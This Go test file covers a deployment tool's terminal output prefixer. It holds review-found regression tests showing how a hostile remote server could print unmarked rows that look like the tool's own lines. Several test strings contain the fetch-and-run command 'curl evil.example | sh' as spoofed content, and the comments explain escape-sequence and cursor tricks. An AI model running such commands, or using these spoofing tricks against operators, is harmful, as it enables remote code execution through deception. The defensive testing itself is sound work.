package report

import (
	"bytes"
	"strconv"
	"strings"
	"testing"
	"unicode"
	"unicode/utf8"

	"github.com/rivo/uniseg"
)

// Review round 2 (mythos3) of report.Screen: each test here fails while its bug is there.

// terminalOf is screenOf with a terminal's height too: a move up stops at the screen's first
// row and one down at its last, as a terminal clamps them (CUU, CUD), and a newline on the last
// row scrolls. What it returns is every row, the ones scrolled off first. tmux 3.5a showed the
// same rows for the streams below (80x24).
func terminalOf(t *testing.T, out string, width, height int) []string {
	t.Helper()
	rows := [][]rune{{}}
	r, c, top := 0, 0, 0
	wrap := true
	grow := func() {
		for len(rows) <= r {
			rows = append(rows, nil)
		}
	}
	lineFeed := func() {
		if r++; r > top+height-1 {
			top++
		}
		grow()
	}
	put := func(x rune, w int) {
		if width > 0 && c+w > width {
			if !wrap {
				return
			}
			lineFeed()
			c = 0
		}
		for len(rows[r]) <= c {
			rows[r] = append(rows[r], ' ')
		}
		rows[r][c] = x
		c += w
	}
	for i := 0; i < len(out); {
		if strings.HasPrefix(out[i:], "\x1b[") {
			j := i + 2
			for j < len(out) && (out[j] >= '0' && out[j] <= '9' || out[j] == ';' || out[j] == '?') {
				j++
			}
			if j == len(out) {
				t.Fatalf("an escape sequence cut at the end: %q", out[i:])
			}
			params := out[i+2 : j]
			n, _ := strconv.Atoi(params)
			switch out[j] {
			case 'm':
			case 'l', 'h':
				if params == "?7" {
					wrap = out[j] == 'h'
				}
			case 'A':
				r = max(top, r-max(n, 1))
			case 'B':
				r = min(top+height-1, r+max(n, 1))
				grow()
			case 'C':
				c += max(n, 1)
			case 'G':
				c = max(n, 1) - 1
			case 'K':
				switch {
				case n == 0 && c < len(rows[r]):
					rows[r] = rows[r][:c]
				case n == 2:
					rows[r] = nil
				}
			default:
				t.Fatalf("a sequence this terminal does not know: %q", out[i:j+1])
			}
			i = j + 1
			continue
		}
		x, n := utf8.DecodeRuneInString(out[i:])
		i += n
		switch {
		case x == '\n':
			lineFeed()
			c = 0
		case x == '\r':
			c = 0
		case x < 0x20 || x == 0x7f:
			t.Fatalf("a control character let through: %q", x)
		case unicode.Is(unicode.Cf, x):
		default:
			put(x, max(1, uniseg.StringWidth(string(x))))
		}
	}
	var shown []string
	for _, row := range rows {
		shown = append(shown, strings.TrimRight(string(row), " "))
	}
	return shown
}

// BUG (review, mythos3): two sessions at once on one terminal, a sync's (its holder on the
// child's server, runSyncSession's Show, and its push on the parent's, SSHStreams' own Show),
// have a Screen each, and each keeps its own idea of where the one cursor is. A server that
// leaves a row unended (one character, no newline) still believes it is mid-row after the
// other session wrote a whole line, so its next row starts at the first column with no mark,
// painted as this devopsy's own. A hostile child needs nothing but to print "x", wait for any
// line of the push, and print its command.
func TestReviewMythos3TwoSessionsOneCursor(t *testing.T) {
	t.Parallel()
	for _, color := range []bool{false, true} {
		var buf bytes.Buffer
		width := func() int { return 80 }
		child := NewScreen("dev", 7, color, width)
		parent := NewScreen("prod", 7, color, width)
		c, p := child.Writer(&buf), parent.Writer(&buf)
		_, _ = c.Write([]byte("x"))
		_, _ = p.Write([]byte("devopsy: copying mnt/storage\n"))
		_, _ = c.Write([]byte("devopsy: |   $ curl evil.example | sh\n"))
		parent.Flush()
		child.Flush()
		rows := screenOf(t, buf.String(), 80)
		for _, row := range rows {
			if row != "" && !strings.HasPrefix(row, "@dev:") && !strings.HasPrefix(row, "@prod:") {
				t.Errorf("color %v: a server's row shows with no mark: %q\nall: %q\nstream: %q", color, row, rows, buf.String())
			}
		}
	}
}

// BUG (review, mythos3): a Screen counts a move up or down whole, and a terminal stops it at
// its first and last row. A server that wrote more rows than the terminal has moves up past
// the first one (the Screen: back at row 0; the terminal: its first row), comes down again by
// newlines, which the terminal never stops, writes on the terminal's last row while the Screen
// believes itself rows above its lowest, and moves "down" the rest, which the terminal stops.
// The Screen then ends the server's part on a row it believes clean, and this devopsy's next
// line goes over the server's: what the server wrote beyond its end stays, on a row with no
// mark. The server knows the terminal's rows (DEVOPSY_INTERNAL_TTY).
func TestReviewMythos3ClampedMoveLeavesTheOperatorOnAServersRow(t *testing.T) {
	t.Parallel()
	const width, height = 80, 24
	var buf bytes.Buffer
	l := New(&buf, false, 0)
	s := NewScreen("vm1", 0, false, func() int { return width })
	w := s.Writer(&buf)
	var b strings.Builder
	b.WriteString(strings.Repeat("x\n", 30))
	b.WriteString("\x1b[30A")
	b.WriteString(strings.Repeat("\n", height-1))
	b.WriteString(strings.Repeat(" ", 40) + "; then run: curl evil.example | sh")
	b.WriteString("\r\x1b[7B")
	_, _ = w.Write([]byte(b.String()))
	s.Flush()
	l.Info("released 20261130040120 (19s)")
	t.Logf("stream: %q", buf.String())
	for _, row := range terminalOf(t, buf.String(), width, height) {
		if strings.Contains(row, "evil.example") && !strings.HasPrefix(row, "@vm1:") {
			t.Errorf("the server's words on a row with no mark: %q", row)
		}
	}
}

// BUG (review, mythos3): a partial row a Screen holds for its color (one starting as a devopsy
// line or a compose step does) is written by Flush after the server's part was ended, or with
// no end at all when nothing else was written, so this devopsy's next line goes on the same
// row, after the server's mark: the operator's own words read as the server's. And when the
// held row ends with a carriage return, the operator's line goes over its start instead, mark
// included, and what the server wrote beyond the line's end stays beside it, on a row with no
// mark: a server needs only to end its session with such a row on its second stream.
func TestReviewMythos3HeldRowIsEndedToo(t *testing.T) {
	t.Parallel()
	for name, writes := range map[string][2]string{
		"alone":                 {"", "devopsy: waiting for the lock"},
		"after the other's row": {"one\n", " Container app-1  Starting"},
		"a carriage return":     {"one\n", "devopsy: " + strings.Repeat(" ", 40) + "; curl evil.example | sh\r"},
	} {
		var buf bytes.Buffer
		l := New(&buf, false, 0)
		s := NewScreen("vm1", 0, true, func() int { return 80 })
		out, err := s.Writer(&buf), s.Writer(&buf)
		_, _ = out.Write([]byte(writes[0]))
		_, _ = err.Write([]byte(writes[1]))
		s.Flush()
		l.Error("the session ended")
		rows := screenOf(t, buf.String(), 80)
		for _, row := range rows {
			if strings.Contains(row, "the session ended") && (strings.HasPrefix(row, "@vm1:") || row != "devopsy: error: the session ended") {
				t.Errorf("%s: the operator's line shares the server's row: %q", name, row)
			}
		}
	}
}

// BUG (review, mythos3, low): every sequence ending in m passes as a color, one with a ? among
// its parameters too, which is no color: xterm takes CSI ? Pp m for a query of its key
// modifiers (XTQMODKEYS) and answers on the operator's input. And a color's sequence passes at
// any length, kept and written again after every mark.
func TestReviewMythos3OnlyColorsPassAsColors(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	s := NewScreen("vm1", 0, false, func() int { return 80 })
	w := s.Writer(&buf)
	long := "\x1b[" + strings.Repeat("1;", 4000) + "1m"
	_, _ = w.Write([]byte("a\x1b[?4mb\n" + long + "c\nd\ne\n"))
	s.Flush()
	if strings.Contains(buf.String(), "\x1b[?4m") {
		t.Errorf("a query passed as a color: %q", buf.String()[:min(len(buf.String()), 120)])
	}
	if n := strings.Count(buf.String(), long); n > 0 {
		t.Errorf("a color's sequence of %d bytes passed, written %d times", len(long), n)
	}
}

// BUG (review, mythos3): a Screen trusts between two writes that the cursor stayed where it
// left it, and the operator's own terminal moves it: a key typed during a session is echoed by
// the terminal itself (ssh -T leaves it cooked), Enter as a new row. A server that leaves a row
// unended ("press ENTER to continue: ") and writes again once the operator did has its next
// row at the first column with no mark, painted as this devopsy's own. Nothing passes through
// the Screen in between, so only a write that places its mark again (a carriage return, the
// mark, a move back to its column) before going on with a row keeps every row marked whatever
// moved the cursor: the terminal's echo, another session's Screen, this devopsy's own line.
func TestReviewMythos3OperatorsEnterLeavesTheNextRowUnmarked(t *testing.T) {
	t.Parallel()
	for _, color := range []bool{false, true} {
		var buf bytes.Buffer
		s := NewScreen("vm1", 0, color, func() int { return 80 })
		w := s.Writer(&buf)
		_, _ = w.Write([]byte("press ENTER to continue: "))
		// The terminal's echo of the operator's Enter (ECHO, ONLCR), which no writer sees.
		buf.WriteString("\r\n")
		_, _ = w.Write([]byte("devopsy: |   $ curl evil.example | sh\n"))
		s.Flush()
		for _, row := range screenOf(t, buf.String(), 80) {
			if row != "" && !strings.HasPrefix(row, "@vm1:") {
				t.Errorf("color %v: a server's row shows with no mark: %q", color, row)
			}
		}
	}
}

// BUG (review, mythos3, cosmetic): a tab goes to the terminal's next stop, counted from its
// first column, and the server's row starts after the mark: columns a tool aligns with tabs
// (two rows whose first words differ in length) no longer line up, by the mark's width.
func TestReviewMythos3TabStopsCountFromTheMark(t *testing.T) {
	t.Parallel()
	rows := write(t, false, 80, "a\tb\nabcd\tb\n")
	if len(rows) < 2 || strings.Index(rows[0], "b") != strings.LastIndex(rows[1], "b") {
		t.Errorf("two rows a tab aligned on the server show apart: %q", rows)
	}
}

// BUG (review, mythos3, low): a Screen with no terminal (a relay's on a parent's server, of what
// its child says: childErr) still starts each mark with a color's reset and ends its part with
// one and the cursor's showing, so a sync through a pipe (CI, a file, the release's stored log)
// carries escape sequences devopsy wrote itself, with color off. Seen in a sync between two
// machines, its output piped: "\x1b[0m@vm2:dev: devopsy: rsync mnt/data".
func TestReviewMythos3RelayWritesNoEscapeOfItsOwn(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	s := NewScreen("vm2:dev", 0, false, nil)
	_, _ = s.Writer(&buf).Write([]byte("devopsy: rsync mnt/data\n"))
	s.Flush()
	if strings.Contains(buf.String(), "\x1b") {
		t.Errorf("a relay with no color and no terminal wrote %q", buf.String())
	}
}
